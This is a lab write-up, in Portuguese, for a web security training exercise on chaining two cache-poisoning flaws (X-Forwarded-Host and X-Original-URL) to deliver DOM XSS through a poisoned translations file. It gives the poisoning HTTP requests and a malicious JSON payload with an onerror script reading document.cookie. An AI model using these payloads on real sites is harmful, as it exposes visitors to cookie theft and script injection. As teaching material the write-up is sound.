# Lab 11 — Combining Web Cache Poisoning Vulnerabilities

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-combining-vulnerabilities  
**Categoria:** Web Cache Poisoning

## Objetivo
Encadear múltiplas vulnerabilidades de cache poisoning para envenenar o cache de um endpoint e redirecionar usuários para uma página com XSS via traduções corrompidas.

## Vulnerabilidade
Combina dois ataques distintos: `X-Forwarded-Host` para envenenas o JSON de traduções e `X-Original-URL` para forçar o redirecionamento de idioma. Um único vetor não seria suficiente — é preciso encadear ambos para que a vítima receba o conteúdo malicioso.

## Passos para resolver
1. Use Param Miner para descobrir `X-Forwarded-Host` e `X-Original-URL` como unkeyed
2. Identifique DOM-XSS na função `initTranslations()` — afeta usuários não-ingleses
3. Configure JSON malicioso no exploit server com payload XSS nas traduções espanholas
4. Ataque 1: Envenenas `/?localized=1` com JSON malicioso via `X-Forwarded-Host`
5. Ataque 2: Envenenas a home page para redirecionar usuários ingleses para `/?localized=1` usando `X-Original-URL: /setlang\es` (a barra invertida é normalizada para `/setlang/es`)
6. Execute ambos os ataques em sequência e mantenha o cache envenenado
7. Quando a vítima visita a home page, é redirecionada para a página com o JSON malicioso que dispara o XSS

## Payload
```http
# Ataque 1 - Envenenar o JSON de traduções
GET /?localized=1 HTTP/1.1
X-Forwarded-Host: EXPLOIT-SERVER-ID.exploit-server.net

# Ataque 2 - Redirecionar usuários para página envenenada
GET / HTTP/1.1
X-Original-URL: /setlang\es

```

JSON malicioso no exploit server:
```json
{"en":{"name":"English"},"es":{"name":"español","translations":{"Return to list":"Volver a la lista","View details":"</a><img src=1 onerror='alert(document.cookie)' />","Description:":"Descripción"}}}
```

## Por que funciona
O Ataque 1 envenena o endpoint `/?localized=1` substituindo a fonte do JSON de traduções pelo exploit server. O Ataque 2 envenena a home page para que redirecione visitantes ingleses para a versão espanhola (onde as traduções maliciosas estão ativas). A barra invertida em `\es` é normalizada pelo servidor para `/es`, fazendo com que o usuário seja redirecionado para a versão em espanhol. A combinação garante que a vítima chegue à página com o JSON corrompido e execute o XSS.
